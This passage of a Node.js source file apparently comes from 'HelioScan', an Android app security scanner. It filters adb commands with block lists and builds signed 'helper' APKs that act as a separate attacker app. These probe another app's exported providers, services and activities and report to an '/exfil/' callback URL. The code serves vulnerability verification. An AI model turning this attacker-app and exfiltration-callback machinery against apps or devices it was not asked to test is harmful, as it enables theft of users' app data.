      for (const entry of fs.readdirSync(target)) chownEvidencePath(path.join(target, entry));
    }
  } catch { /* best effort */ }
}

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function condenseUiDumpOutput(value) {
  const text = String(value || "");
  if (!/<hierarchy|<node/i.test(text)) return text;
  const decode = (item) => String(item || "")
    .replace(/&#10;/g, "\n").replace(/&#9;/g, "\t").replace(/&quot;/g, '"')
    .replace(/&apos;/g, "'").replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&amp;/g, "&");
  const texts = [...text.matchAll(/text="([^"]*)"/g)].map((match) => decode(match[1]));
  const matched = texts.find((item) => /uid=\d+\([^)]*\)\s+gid=\d+\(/i.test(item))
    || texts.find((item) => /Row:\s*\d+|SQLiteException|No result found|HELIOSCAN|Error while accessing provider/i.test(item));
  return matched ? `Relevant output:\n${matched.slice(0, MAX_OUTPUT)}` : text;
}

function validateCommands(commands, { allowStateChanging = false } = {}) {
  if (!Array.isArray(commands) || !commands.length) return "No commands were supplied.";
  if (commands.length > 20) return "Too many commands.";
  for (const command of commands) {
    const argv = Array.isArray(command?.argv) ? command.argv.map((item) => String(item ?? "")) : null;
    if (!argv || !argv.length) return "Every command needs a non-empty argv array.";
    if (command?.kind === "tool") {
      if (!["keytool", "apksigner", "curl"].includes(argv[0])) return `Local tool ${argv[0]} is not allowed.`;
      if (["keytool", "apksigner"].includes(argv[0]) && !argv.includes("<APK_PATH>")) {
        return "Local tool command must reference <APK_PATH>.";
      }
      if (argv[0] === "curl" && !argv.slice(1).some((arg) => /^https?:\/\//i.test(arg))) {
        return "curl command must include an http(s) URL.";
      }
      continue;
    }
    if (!ALLOWED_COMMANDS.has(argv[0])) return `adb ${argv[0]} is not allowed.`;
    if (argv[0] === "shell") {
      if (argv.some((item) => BLOCKED_TOKENS.has(item.toLowerCase()))) {
        return `Destructive command blocked: adb ${argv.join(" ")}`;
      }
      const joined = argv.slice(1).join(" ");
      if (!allowStateChanging && BLOCKED_PHRASES.some((pattern) => pattern.test(joined))) {
        return `State-changing command blocked: adb ${argv.join(" ")}`;
      }
    }
    if (["uninstall", "install", "install-multiple"].includes(argv[0])) {
      return `Package manager commands are controlled by the runner: adb ${argv.join(" ")}`;
    }
  }
  return null;
}

function packageManagerCommand(commands) {
  if (!Array.isArray(commands)) return null;
  for (const command of commands) {
    const argv = Array.isArray(command?.argv) ? command.argv.map((item) => String(item ?? "")) : [];
    if (PACKAGE_MANAGER_COMMANDS.has(argv[0])) return argv;
  }
  return null;
}

function sha256File(file) {
  return crypto.createHash("sha256").update(fs.readFileSync(file)).digest("hex");
}

function validateHelperExtras(extras) {
  const source = extras && typeof extras === "object" && !Array.isArray(extras) ? extras : {};
  const safeExtras = {};
  for (const key of Object.keys(source).slice(0, 20)) {
    if (!/^[A-Za-z0-9_.-]{1,80}$/.test(key)) continue;
    const value = source[key];
    if (value == null) continue;
    if (!["string", "number", "boolean"].includes(typeof value)) continue;
    safeExtras[key] = typeof value === "string" ? value.slice(0, 1000) : value;
  }
  return safeExtras;
}

function validateHelperStep(input, { defaults = {}, packageName = "", index = 0 } = {}) {
  const spec = input && typeof input === "object" ? input : {};
  const operation = String(spec.operation || "").trim();
  if (!HELPER_STEP_OPERATIONS.has(operation)) {
    throw new Error(`Unsupported helper mission step ${index + 1} operation: ${operation || "(missing)"}`);
  }
  const targetPackage = String(spec.target_package || defaults.target_package || "").trim();
  if (targetPackage && (!HELPER_PACKAGE_RE.test(targetPackage) || targetPackage.length > 120)) {
    throw new Error(`target_package for mission step ${index + 1} must be a valid Android package name.`);
  }
  if (targetPackage && packageName && targetPackage === packageName) {
    throw new Error(`mission step ${index + 1} target_package must differ from package_name.`);
  }
  const targetComponent = String(spec.target_component ?? defaults.target_component ?? "").trim();
  if (targetComponent && (!HELPER_COMPONENT_RE.test(targetComponent) || targetComponent.length > 200)) {
    throw new Error(`target_component for mission step ${index + 1} must use the package/class form.`);
  }
  const action = String(spec.action ?? defaults.action ?? "").trim();
  if (action && (!HELPER_ACTION_RE.test(action) || action.length > 200)) {
    throw new Error(`action for mission step ${index + 1} must be a valid Android action name.`);
  }
  const data = String(spec.data ?? defaults.data ?? "").trim();
  if (data && (data.length > 2048 || !/^[a-z][a-z0-9+.-]*(?:\{[^}]+\})*:\/\//i.test(data))) {
    throw new Error(`data for mission step ${index + 1} must be a URI.`);
  }
  const minSdk = Math.max(21, Math.min(35, Number(spec.min_sdk || defaults.min_sdk) || 21));
  const targetSdk = Math.max(minSdk, Math.min(35, Number(spec.target_sdk || defaults.target_sdk) || API_LEVEL));
  return {
    operation,
    target_package: targetPackage,
    target_component: targetComponent,
    action,
    data,
    extras: validateHelperExtras(spec.extras || defaults.extras),
    observe_tap: spec.observe_tap === true,
    seed_target: spec.seed_target === true,
    min_sdk: minSdk,
    target_sdk: targetSdk,
  };
}

function validateHelperSpec(input) {
  const spec = input && typeof input === "object" ? input : {};
  const packageName = String(spec.package_name || "").trim();
  if (!HELPER_PACKAGE_RE.test(packageName) || packageName.length > 120
    || HELPER_RESERVED_PACKAGES.some((pattern) => pattern.test(packageName))) {
    throw new Error("package_name must be a valid, non-reserved Android package name.");
  }
  const permissions = (Array.isArray(spec.permissions) ? spec.permissions : [])
    .map((item) => String(item || "").trim())
    .filter(Boolean);
  if (permissions.length > 20) throw new Error("At most 20 permissions are allowed.");
  for (const permission of permissions) {
    if (!HELPER_PERMISSION_RE.test(permission) || permission.length > 150) {
      throw new Error(`Invalid permission: ${permission}`);
    }
  }
  const rawSteps = Array.isArray(spec.steps) ? spec.steps.slice(0, MAX_HELPER_STEPS) : [];
  const operation = rawSteps.length ? "mission" : String(spec.operation || "permission").trim();
  if (operation === "mission" && !rawSteps.length) throw new Error("A mission needs at least one step.");
  if (operation !== "mission" && !HELPER_STEP_OPERATIONS.has(operation)) throw new Error(`Unsupported helper operation: ${operation}`);
  if (rawSteps.length && spec.operation && !["mission", "permission"].includes(String(spec.operation))) {
    throw new Error("A multi-step helper must use the mission operation.");
  }
  const targetPackage = String(spec.target_package || "").trim();
  if (targetPackage && (!HELPER_PACKAGE_RE.test(targetPackage) || targetPackage.length > 120)) {
    throw new Error("target_package must be a valid Android package name.");
  }
  if (targetPackage && packageName === targetPackage) {
    throw new Error("package_name must differ from target_package.");
  }
  const targetComponent = String(spec.target_component || "").trim();
  if (targetComponent && (!HELPER_COMPONENT_RE.test(targetComponent) || targetComponent.length > 200)) {
    throw new Error("target_component must use the package/class form.");
  }
  const action = String(spec.action || "").trim();
  if (action && (!HELPER_ACTION_RE.test(action) || action.length > 200)) {
    throw new Error("action must be a valid Android action name.");
  }
  const data = String(spec.data || "").trim();
  if (data && (data.length > 2048 || !/^[a-z][a-z0-9+.-]*(?:\{[^}]+\})*:\/\//i.test(data))) {
    throw new Error("data must be a URI.");
  }
  const minSdk = Math.max(21, Math.min(35, Number(spec.min_sdk) || 21));
  const targetSdk = Math.max(minSdk, Math.min(35, Number(spec.target_sdk) || API_LEVEL));
  const defaults = {
    target_package: targetPackage,
    target_component: targetComponent,
    action,
    data,
    extras: validateHelperExtras(spec.extras),
    min_sdk: minSdk,
    target_sdk: targetSdk,
  };
  const steps = rawSteps.map((item, index) => validateHelperStep(item, { defaults, packageName, index }));
  const missionId = String(spec.mission_id || "").trim().slice(0, 120);
  if (missionId && !/^[A-Za-z0-9_.:-]+$/.test(missionId)) {
    throw new Error("mission_id contains unsupported characters.");
  }
  const callbackUrl = String(spec.callback_url || "").trim();
  if (callbackUrl && (callbackUrl.length > 600 || !/^https?:\/\/[^\s]+$/i.test(callbackUrl))) {
    throw new Error("callback_url must be an http(s) URL.");
  }
  const callbackToken = String(spec.callback_token || "").trim();
  if (callbackToken && !/^[a-f0-9]{16,64}$/i.test(callbackToken)) {
    throw new Error("callback_token is invalid.");
  }
  return {
    package_name: packageName,
    label: String(spec.label || "HelioScan probe").replace(/[<&>]/g, "").slice(0, 60),
    permissions,
    operation,
    target_package: targetPackage || steps.find((item) => item.target_package)?.target_package || "",
    target_component: targetComponent,
    action,
    data,
    extras: validateHelperExtras(spec.extras),
    observe_tap: spec.observe_tap === true,
    seed_target: spec.seed_target === true,
    mission_id: missionId,
    callback_url: callbackUrl,
    callback_token: callbackToken,
    min_sdk: minSdk,
    target_sdk: targetSdk,
    ...(steps.length ? { steps } : {}),
  };
}

async function buildHelperApk(spec, reviewId) {
  if (!/^[A-Za-z0-9_-]+$/.test(reviewId)) throw new Error("A valid review_id is required.");
  // Reuse an identical helper that was already built for this review so a
  // repeated verification does not accumulate copies of the same APK.
  const effectivePermissions = [...new Set([...(Array.isArray(spec.permissions) ? spec.permissions : []), "android.permission.INTERNET"])];
  const specHash = crypto.createHash("sha256").update(JSON.stringify({ ...spec, permissions: effectivePermissions })).digest("hex");
  const existingDir = path.join(DATA_DIR, "reviews", reviewId, "helper-apks");
  if (fs.existsSync(existingDir)) {
    for (const entry of fs.readdirSync(existingDir)) {
      if (!entry.endsWith(".json")) continue;
      try {
        const metadata = JSON.parse(fs.readFileSync(path.join(existingDir, entry), "utf8"));
        if (metadata.spec_hash === specHash
          && metadata.apk_path
          && fs.existsSync(path.join(DATA_DIR, metadata.apk_path))) {
          return metadata;
        }
      } catch {
        // Ignore unreadable metadata and build a fresh helper.
      }
    }
  }
  const sdkRoot = process.env.ANDROID_SDK_ROOT || process.env.ANDROID_HOME || "/opt/android-sdk";
  const androidJar = path.join(sdkRoot, "platforms", `android-${API_LEVEL}`, "android.jar");
  if (!fs.existsSync(androidJar)) {
    throw new Error(`android.jar is missing at ${androidJar}; rebuild the android-runner image with platforms;android-${API_LEVEL}.`);
  }
  const manifestTemplate = path.join(HELPER_TEMPLATE_DIR, "AndroidManifest.xml");
  const javaTemplate = path.join(HELPER_TEMPLATE_DIR, "ProbeActivity.java");
  const stringsTemplate = path.join(HELPER_TEMPLATE_DIR, "strings.xml");
  for (const file of [manifestTemplate, javaTemplate, stringsTemplate]) {
    if (!fs.existsSync(file)) throw new Error(`Helper APK template is missing: ${file}`);
  }
  const temp = fs.mkdtempSync(path.join(os.tmpdir(), "helioscan-helper-"));
  try {
    const packageDir = spec.package_name.replace(/\./g, path.sep);
    const javaDir = path.join(temp, "java", packageDir);
    const resDir = path.join(temp, "res", "values");
    const genDir = path.join(temp, "gen");
    const classesDir = path.join(temp, "classes");
    const dexDir = path.join(temp, "dex");
    fs.mkdirSync(javaDir, { recursive: true });
    fs.mkdirSync(resDir, { recursive: true });
    fs.mkdirSync(genDir, { recursive: true });
    fs.mkdirSync(classesDir, { recursive: true });
    fs.mkdirSync(dexDir, { recursive: true });

    const permissionLines = effectivePermissions
      .map((permission) => `    <uses-permission android:name="${permission}" />`)
      .join("\n");
    const missionSteps = spec.operation === "mission" && Array.isArray(spec.steps) ? spec.steps : [];
    const targetPackages = [...new Set([spec.target_package, ...missionSteps.map((step) => step.target_package)].filter(Boolean))];
    const queryAuthorities = [...new Set([
      (String(spec.data || "").match(/^content:\/\/([^/]+)/i) || [])[1],
      ...missionSteps.map((step) => (String(step.data || "").match(/^content:\/\/([^/]+)/i) || [])[1]),
    ].filter(Boolean))];
    const queryLines = [
      ...targetPackages.map((targetPackage) => `    <package android:name="${targetPackage}" />`),
      ...queryAuthorities.map((authority) => `    <provider android:authorities="${authority}" />`),
    ].join("\n");
    const queriesBlock = queryLines ? `<queries>\n${queryLines}\n</queries>` : "";
    const manifestPath = path.join(temp, "AndroidManifest.xml");
    fs.writeFileSync(manifestPath, fs.readFileSync(manifestTemplate, "utf8")
      .replaceAll("__PACKAGE__", spec.package_name)
      .replaceAll("__PERMISSIONS__", permissionLines)
      .replaceAll("__QUERIES__", queriesBlock)
      .replaceAll("__MIN_SDK__", String(spec.min_sdk))
      .replaceAll("__TARGET_SDK__", String(spec.target_sdk)), "utf8");
    fs.writeFileSync(path.join(resDir, "strings.xml"), fs.readFileSync(stringsTemplate, "utf8")
      .replaceAll("__LABEL__", spec.label), "utf8");
    const javaPath = path.join(javaDir, "ProbeActivity.java");
    fs.writeFileSync(javaPath, fs.readFileSync(javaTemplate, "utf8")
      .replaceAll("__PACKAGE__", spec.package_name), "utf8");
    const mission = {
      mission_id: spec.mission_id || "",
      operation: spec.operation,
      permission: spec.operation === "permission" ? (spec.permissions?.[0] || "") : "",
      target_package: spec.target_package,
      target_component: spec.target_component,
      action: spec.action,
      data: spec.data,
      extras: spec.extras || {},
      permissions: effectivePermissions,
      callback_url: spec.callback_url || "",
      callback_token: spec.callback_token || "",
      ...(missionSteps.length ? { steps: missionSteps } : {}),
    };
    const missionPath = path.join(javaDir, "Mission.java");
    const missionB64 = Buffer.from(JSON.stringify(mission), "utf8").toString("base64");
    fs.writeFileSync(missionPath, `package ${spec.package_name};\n\npublic final class Mission {\n    public static final String BASE64 = "${missionB64}";\n}\n`, "utf8");

    const runStep = async (name, argv, timeoutMs = 120000) => {
      const result = await run(argv, { timeoutMs, maxOutput: 30000 });
      if (result.code !== 0) {
        throw new Error(`${name} failed: ${String(result.stderr || result.stdout || "").slice(-1200)}`);
      }
      return result;
    };

    const compiledRes = path.join(temp, "compiled-res.zip");
    const baseApk = path.join(temp, "base.apk");
    await runStep("aapt2 compile", ["aapt2", "compile", "--dir", path.join(temp, "res"), "-o", compiledRes]);
    await runStep("aapt2 link", [
      "aapt2", "link", "-o", baseApk, "-I", androidJar,
      "--manifest", manifestPath, "--java", genDir, "-R", compiledRes,
      "--min-sdk-version", String(spec.min_sdk),
      "--target-sdk-version", String(spec.target_sdk),
      "--auto-add-overlay",
    ]);
    const rJava = path.join(genDir, packageDir, "R.java");
    if (!fs.existsSync(rJava)) throw new Error("aapt2 did not generate R.java for the helper APK.");
    await runStep("javac", [
      "javac", "-source", "8", "-target", "8", "-classpath", androidJar,
      "-d", classesDir, rJava, javaPath, missionPath,
    ]);
    const classesJar = path.join(temp, "classes.jar");
    await runStep("jar", ["jar", "cf", classesJar, "-C", classesDir, "."]);
    await runStep("d8", ["d8", "--lib", androidJar, "--min-api", String(spec.min_sdk), "--output", dexDir, classesJar]);
    const dexFile = path.join(dexDir, "classes.dex");
    if (!fs.existsSync(dexFile)) throw new Error("d8 did not produce classes.dex.");
    await runStep("zip", ["zip", "-j", baseApk, dexFile]);
    const alignedApk = path.join(temp, "aligned.apk");
    await runStep("zipalign", ["zipalign", "-p", "-f", "4", baseApk, alignedApk]);
    const keystore = path.join(temp, "helper.keystore");
    await runStep("keytool", [
      "keytool", "-genkeypair", "-noprompt",
      "-keystore", keystore,
      "-storepass", "android",
      "-keypass", "android",
      "-alias", "helioscan",
      "-keyalg", "RSA",
      "-keysize", "2048",
      "-validity", "10000",
      "-dname", "CN=HelioScan Helper,O=HelioScan,C=US",
    ]);
    const signedApk = path.join(temp, "helper-signed.apk");
    await runStep("apksigner", [
      "apksigner", "sign",
      "--ks", keystore,
      "--ks-pass", "pass:android",
      "--key-pass", "pass:android",
      "--ks-key-alias", "helioscan",
      "--out", signedApk,
      alignedApk,
    ], 180000);
    const verify = await run(["apksigner", "verify", "--print-certs", signedApk], { timeoutMs: 30000, maxOutput: 10000 });
    const certificate = (String(verify.stdout || "").match(/certificate SHA-256 digest:\s*([0-9a-f:]+)/i) || [])[1] || null;

    const helperId = `helper-${Date.now()}-${crypto.randomBytes(4).toString("hex")}`;
    const helperDir = path.join(DATA_DIR, "reviews", reviewId, "helper-apks");
    fs.mkdirSync(helperDir, { recursive: true });
    // The API runs as the unprivileged node user and must be able to delete
    // old helper artifacts. Files built by the root runner otherwise leave a
    // root-owned directory that returns EACCES on unlink.
    chownEvidencePath(helperDir);
    const finalPath = path.join(helperDir, `${helperId}.apk`);
    fs.copyFileSync(signedApk, finalPath);
    const metadata = {
      helper_id: helperId,
      package_name: spec.package_name,
      label: spec.label,
      permissions: effectivePermissions,
      operation: spec.operation,
      target_package: spec.target_package,
      target_component: spec.target_component,
      action: spec.action,
      data: spec.data,
      extras: spec.extras,
      ...(Array.isArray(spec.steps) ? { steps: spec.steps } : {}),
      mission_id: spec.mission_id || null,
      callback_url: spec.callback_url || null,
      callback_token: spec.callback_token || null,
      spec_hash: specHash,
      apk_path: path.relative(DATA_DIR, finalPath).split(path.sep).join("/"),
      sha256: sha256File(finalPath),
      size: fs.statSync(finalPath).size,
      certificate_sha256: certificate,
      built_at: new Date().toISOString(),
    };
    fs.writeFileSync(path.join(helperDir, `${helperId}.json`), `${JSON.stringify({ spec, ...metadata }, null, 2)}\n`, "utf8");
    chownEvidencePath(helperDir);
    return metadata;
  } finally {
    fs.rmSync(temp, { recursive: true, force: true });
  }
}

function helperProbeStatus(operation, probe) {
  if (!probe) return "inconclusive";
  if (operation === "mission") {
    const steps = Array.isArray(probe.steps) ? probe.steps : [];
    if (!steps.length) return probe.succeeded === true ? "confirmed" : "inconclusive";
    const statuses = steps.map((step) => helperProbeStatus(step?.operation, step?.result));
    if (statuses.some((status) => status === "not_reproduced")) return "not_reproduced";
    if (statuses.every((status) => status === "confirmed")) {
      return probe.succeeded === false ? "not_reproduced" : "confirmed";
    }
    return "inconclusive";
  }
  if (operation === "permission") return probe.granted === true ? "confirmed" : "not_reproduced";
  if (operation === "start_activity" || operation === "start_service" || operation === "send_broadcast") {
    return probe.started === true ? "confirmed" : "not_reproduced";
  }
  if (operation === "bind_service" || operation === "probe_service") {
    if (probe.security_exception === true || probe.requested === false) return "not_reproduced";
    // onNullBinding still means another app was allowed to bind. onBind returned
    // null, so there is no interface to call, but the export is confirmed.
    if (probe.bound === true || probe.requested === true) return "confirmed";
    return "not_reproduced";
  }
  if (operation === "query_provider") return Number(probe.rows) > 0 ? "confirmed" : "not_reproduced";
  if (operation === "call_provider") {
    return probe.called === true && probe.ok !== false ? "confirmed" : "not_reproduced";
  }
  if (operation === "open_provider_file") return probe.read === true ? "confirmed" : "not_reproduced";
  return "inconclusive";
}

function binderReplyReturnedData(item) {
  if (!item || item.data_returned !== true) return false;
  if (item.exception || item.security_exception || item.error) return false;
  const excerpt = String(item.reply_excerpt || "")
    .replace(/\./g, "")
    .replace(/\s+/g, " ")
    .trim();
  if (excerpt.length < 4) return false;
  if (/Bad magic number for Bundle|Unknown URI type|BadParcelableException|IllegalArgumentException|IllegalStateException|SecurityException|RemoteException|NullPointerException|Parcelable|unparcel/i.test(excerpt)) return false;
  return /[A-Za-z0-9_@.-]{4,}/.test(excerpt);
}

function helperProbeHasTargetData(operation, probe) {
  if (!probe || typeof probe !== "object") return false;
  const op = String(operation || "");
  if (op === "mission") {
    return Array.isArray(probe.steps) && probe.steps.some((step) => helperProbeHasTargetData(step?.operation, step?.result));
  }
  if (op === "query_provider") {
    return Number(probe.rows) > 0 && (
      Boolean(String(probe.excerpt || "").trim())
      || Boolean(probe.values && typeof probe.values === "object" && Object.keys(probe.values).length)
      || (Array.isArray(probe.columns) && probe.columns.length > 0)
    );
  }
  if (op === "open_provider_file") {
    return probe.read === true && (
      Boolean(String(probe.excerpt || probe.content || "").trim())
      || Number(probe.bytes) > 0
    );
  }
  if (op === "call_provider") {
    return probe.called === true && probe.ok !== false && (
      Boolean(String(probe.excerpt || "").trim())
      || Boolean(probe.result && typeof probe.result === "object" && Object.keys(probe.result).length)
    );
  }
  if (op === "probe_service" || op === "bind_service") {
    return Array.isArray(probe.transactions) && probe.transactions.some(binderReplyReturnedData);
  }
  return false;
}

function helperMissionStepSummary(step) {
  const result = step?.result && typeof step.result === "object" ? step.result : {};
  const operation = String(step?.operation || "probe").replace(/_/g, " ");
  if (result.error) return `${operation} failed (${String(result.error).slice(0, 120)})`;
  if (operation === "query provider") return `query_provider returned ${Number(result.rows) || 0} row(s)`;
  if (operation === "call provider") return `call_provider ${result.method || "call"} ok=${result.ok !== false}`;
  if (operation === "open provider file") return `open_provider_file read=${result.read === true}`;
  if (operation === "start activity") return `start_activity started=${result.started === true}`;
  if (operation === "probe service" || operation === "bind service") return `${step.operation} bound=${result.bound === true}`;
  if (result.granted !== undefined) return `${operation} granted=${result.granted === true}`;
  return `${operation}${result.error ? ` (${String(result.error).slice(0, 100)})` : ""}`;
}

async function packageStateSnapshot(packageName) {
  const snapshot = new Map();
  if (!packageName) return snapshot;
  await adb(["root"], { timeoutMs: 20000 }).catch(() => null);
  const script = `for d in /data/data/${packageName}/shared_prefs /data/data/${packageName}/databases; do [ -d "$d" ] || continue; find "$d" -maxdepth 3 -type f 2>/dev/null | while read f; do stat -c '%n %s %Y' "$f" 2>/dev/null; done; done`;
  const result = await adb(["shell", script], { timeoutMs: 30000, maxOutput: 200000 }).catch(() => null);
  for (const line of String(result?.stdout || "").split(/\r?\n/)) {
    const match = line.match(/^(\/\S+)\s+(\d+)\s+(\d+)$/);
    if (match) snapshot.set(match[1], `${match[2]}:${match[3]}`);
  }
  return snapshot;
}

function stateChangeEffect(before, after) {
  const changed = [];
  for (const [file, meta] of after) {
    if (before.get(file) !== meta) changed.push(file);
  }
  for (const file of before.keys()) {
    if (!after.has(file)) changed.push(file);
  }
  if (!changed.length) return null;
  return {
    type: "state_change",
    confidence: "low",
    summary: `${changed.length} application data file${changed.length === 1 ? "" : "s"} changed during the probe.`,
    files: changed.slice(0, 8),
  };
}

function serviceDataEffect(probe) {
  const transactions = Array.isArray(probe?.transactions) ? probe.transactions : [];
  const returned = transactions.filter(binderReplyReturnedData);
  if (!returned.length) return null;
  return {
    type: "data_returned",
    confidence: "high",
    summary: `Binder transaction ${returned.map((item) => item.code).join(", ")} returned ${returned.length === 1 ? "application data" : "application data replies"} to the helper package.`,
    transactions: returned.slice(0, 3),
  };
}

function parseProbeResult(raw) {
  const text = String(raw || "").trim();
  if (!text) return null;
  try { return JSON.parse(text); } catch { /* A null-binding result used to close the object too early. */ }
  const start = text.indexOf("{");
  if (start < 0) return null;
  let depth = 0;
  let end = -1;
  for (let index = start; index < text.length; index += 1) {
    const char = text[index];
    if (char === "{") depth += 1;
    else if (char === "}") {
      depth -= 1;
      if (depth === 0) {
        end = index;
        break;
      }
    }
  }
  if (end < 0) return null;
  let probe;
  try { probe = JSON.parse(text.slice(start, end + 1)); } catch { return null; }
  const rest = text.slice(end + 1).trim().match(/^,\s*"error"\s*:\s*"((?:\\.|[^"\\])*)"/);
  if (rest && probe && typeof probe === "object" && probe.error == null) {
    probe.error = rest[1].replace(/\\"/g, "\"").replace(/\\n/g, "\n");
  }
  return probe;
}

function helperProbeReason(operation, probe, status) {
  const label = String(operation || "probe").replace(/_/g, " ");
  if (!probe) return "The helper APK did not report an HELIOSCAN_PROBE_RESULT log line.";
  if (operation === "mission" && Array.isArray(probe.steps)) {
    const summary = probe.steps.map((step, index) => `${index + 1}. ${helperMissionStepSummary(step)}`).join(" -> ");
    if (status === "confirmed") return `The helper APK (different package) completed a ${probe.steps.length}-step mission under one attacker UID: ${summary}.`;
    if (status === "not_reproduced") return `The helper APK mission stopped or was denied: ${summary}.`;
    return probe.error || `The helper APK mission returned an inconclusive result: ${summary}.`;
  }
  if (status === "confirmed" && probe.error === "null binding") {
    return "Another app was allowed to bind. The service accepted the connection and returned a null binder.";
  }
  if (status === "confirmed") return `The helper APK confirmed the ${label} behavior.`;
  if (status === "not_reproduced") return probe.error
    ? `The helper APK did not reproduce the ${label} behavior: ${probe.error}.`
    : `The helper APK did not reproduce the ${label} behavior.`;
  return probe.error || `The helper APK returned an inconclusive ${label} result.`;
}

function publicHelperMetadata(metadata) {
  if (!metadata || typeof metadata !== "object") return metadata;
  const { callback_token, spec, ...rest } = metadata;
  const cleanSpec = spec && typeof spec === "object" ? { ...spec } : null;
  if (cleanSpec) delete cleanSpec.callback_token;
  return { ...rest, ...(cleanSpec ? { spec: cleanSpec } : {}) };
}

async function handleHelperBuild(payload) {
  const reviewId = String(payload.review_id || "");
  if (!/^[A-Za-z0-9_-]+$/.test(reviewId)) {
    return { status: 400, body: { error: "A valid review_id is required." } };
  }
  try {
    const input = payload.spec && typeof payload.spec === "object" ? { ...payload.spec } : {};
    if (!input.callback_token) input.callback_token = crypto.randomBytes(16).toString("hex");
    if (!input.callback_url) {
      const base = String(process.env.ANDROID_EXFIL_CALLBACK_BASE_URL || `http://10.0.2.2:${PORT}`).replace(/\/+$/, "");
      input.callback_url = `${base}/exfil/${input.callback_token}`;
    }
    const spec = validateHelperSpec(input);
    const metadata = await buildHelperApk(spec, reviewId);
    return { status: 200, body: { status: "built", ...publicHelperMetadata(metadata) } };
  } catch (error) {
    return { status: 400, body: { error: String(error?.message || error) } };
  }
}

async function handleHelperRun(payload) {
  const reviewId = String(payload.review_id || "");
  const helperId = String(payload.helper_id || "");
  if (!/^[A-Za-z0-9_-]+$/.test(reviewId) || !/^helper-[A-Za-z0-9-]+$/.test(helperId)) {
    return { status: 400, body: { error: "A valid review_id and helper_id are required." } };
  }
  const helperEncryptionKey = typeof payload.encryption_public_key === "string"
    && payload.encryption_public_key.includes("BEGIN PUBLIC KEY")
    ? payload.encryption_public_key
    : null;
  if (!payload.allow_state_changing) {
    return {
      status: 200,
      body: {
        status: "skipped",
        reason: "Installing a helper APK is state-changing; enable state-changing testing explicitly.",
      },
    };
  }
  const helperDir = path.join(DATA_DIR, "reviews", reviewId, "helper-apks");
  const metaPath = path.join(helperDir, `${helperId}.json`);
  const apkPath = path.join(helperDir, `${helperId}.apk`);
  if (!fs.existsSync(metaPath) || !fs.existsSync(apkPath)) {
    return { status: 404, body: { error: "The helper APK was not found for this review." } };
  }
  let metadata;
  try {
    metadata = JSON.parse(fs.readFileSync(metaPath, "utf8"));
  } catch {
    return { status: 400, body: { error: "The helper APK metadata is invalid." } };
  }
  if (Array.isArray(payload.gate_hints) && payload.gate_hints.length) state.gateHints = payload.gate_hints;
  const spec = metadata.spec || metadata;
  const apkRelative = String(payload.apk_path || "");
  let targetApk = null;
  if (apkRelative) {
    targetApk = path.resolve(DATA_DIR, apkRelative);
    if (!targetApk.startsWith(`${DATA_DIR}${path.sep}`) || !fs.existsSync(targetApk)) {
      return { status: 400, body: { error: "The uploaded package is not available." } };
    }
  }
  const helperDeviceMode = normalizeDeviceMode(payload.device_mode);
  const helperFilename = String(payload.filename || (targetApk ? path.basename(targetApk) : ""));
  const helperTargetAbis = targetApk ? await apkNativeAbis(targetApk, helperFilename).catch(() => []) : [];
  let helperStripNative = false;
  if (targetApk) {
    const prepared = await prepareEmulatorForPackage({
      apkFile: targetApk,
      filename: helperFilename,
      nativeAbis: helperTargetAbis,
      deviceMode: helperDeviceMode,
    });
    if (!prepared.ok) {
      return {
        status: 200,
        body: {
          status: "skipped",
          reason: prepared.reason,
          helper: publicHelperMetadata(metadata),
          commands: [],
          device: state.serial,
          api_level: state.apiLevel,
          duration_ms: 0,
        },
      };
    }
    helperStripNative = Boolean(prepared.stripNative);
  } else {
    await ensureEmulator({ prefer32: state.avd === AVD_NAME_32, mode: helperDeviceMode });
  }
  beginRun();
  const started = Date.now();
  const commands = [];
  let installed = false;
  let installedTarget = null;
  try {
    if (targetApk) {
      const targetInstall = await installPackage(
        targetApk,
        String(payload.filename || path.basename(targetApk)),
        payload.package_name || null,
        { stripNative: helperStripNative },
      );
      if (targetInstall.error) {
        return {
          status: 200,
          body: {
            status: "failed",
            reason: `Target APK install failed: ${String(targetInstall.error).slice(-800)}`,
            helper: publicHelperMetadata(metadata),
            commands,
            device: state.serial,
            api_level: state.apiLevel,
            duration_ms: Date.now() - started,
          },
        };
      }
      if (targetInstall.skipped) {
        return {
          status: 200,
          body: {
            status: "skipped",
            reason: targetInstall.reason,
            helper: publicHelperMetadata(metadata),
            commands,
            device: state.serial,
            api_level: state.apiLevel,
            duration_ms: Date.now() - started,
          },
        };
      }
      installedTarget = targetInstall.packageName;
    }
    if (payload.package_name && metadata.package_name === payload.package_name) {
      return {
        status: 200,
        body: {
          status: "failed",
          reason: "The helper package must differ from the target package.",
          helper: publicHelperMetadata(metadata),
          commands,
          device: state.serial,
          api_level: state.apiLevel,
          duration_ms: Date.now() - started,
        },
      };
    }
    const install = await adb(["install", "-r", "-t", apkPath], { timeoutMs: 180000, maxOutput: 20000 });
    commands.push({
      id: "helper-install",
      argv: ["install", "-r", "-t", apkPath],
      exit_code: install.code,
      stdout: install.stdout,
      stderr: install.stderr,
      timed_out: install.timedOut,
      duration_ms: install.duration_ms,
    });
    if (install.code !== 0 || !/Success/i.test(install.stdout)) {
      return {
        status: 200,
        body: {
          status: "failed",
          reason: `Helper APK install failed: ${String(install.stderr || install.stdout || "").slice(-800)}`,
          helper: publicHelperMetadata(metadata),
          commands,
          device: state.serial,
          api_level: state.apiLevel,
          duration_ms: Date.now() - started,
        },
      };
    }
    installed = true;
    // Service and provider preconditions commonly assume the app has been
    // launched once so it seeds local state. Do that before the helper probe.
    // Scanner helper probes reuse the already-installed target package, so use
    // the spec's target_package when this request did not install it.
    const seedTarget = installedTarget || String(spec.target_package || "");
    const missionSteps = spec.operation === "mission" && Array.isArray(spec.steps) ? spec.steps : [];
    const operations = spec.operation === "mission" ? missionSteps.map((item) => item.operation) : [spec.operation];
    const seedNeeded = operations.some((operation) => ["probe_service", "bind_service", "query_provider", "call_provider", "open_provider_file"].includes(operation))
      || (spec.operation === "start_activity" && spec.seed_target === true)
      || missionSteps.some((item) => item.operation === "start_activity" && item.seed_target === true);
    if (seedTarget && seedNeeded) {
      await launchApp(seedTarget, "").catch(() => null);
      await sleep(1600);
    }
    const beforeState = operations.some((operation) => ["start_activity", "send_broadcast"].includes(operation))
      ? await packageStateSnapshot(spec.target_package)
      : null;
    await adb(["logcat", "-c"], { timeoutMs: 15000 }).catch(() => null);
    const exfilToken = String(spec.callback_token || "");
    const attackerPageToken = /^[a-f0-9]{16,64}$/i.test(String(payload.attacker_page_token || ""))
      ? String(payload.attacker_page_token).toLowerCase()
      : "";
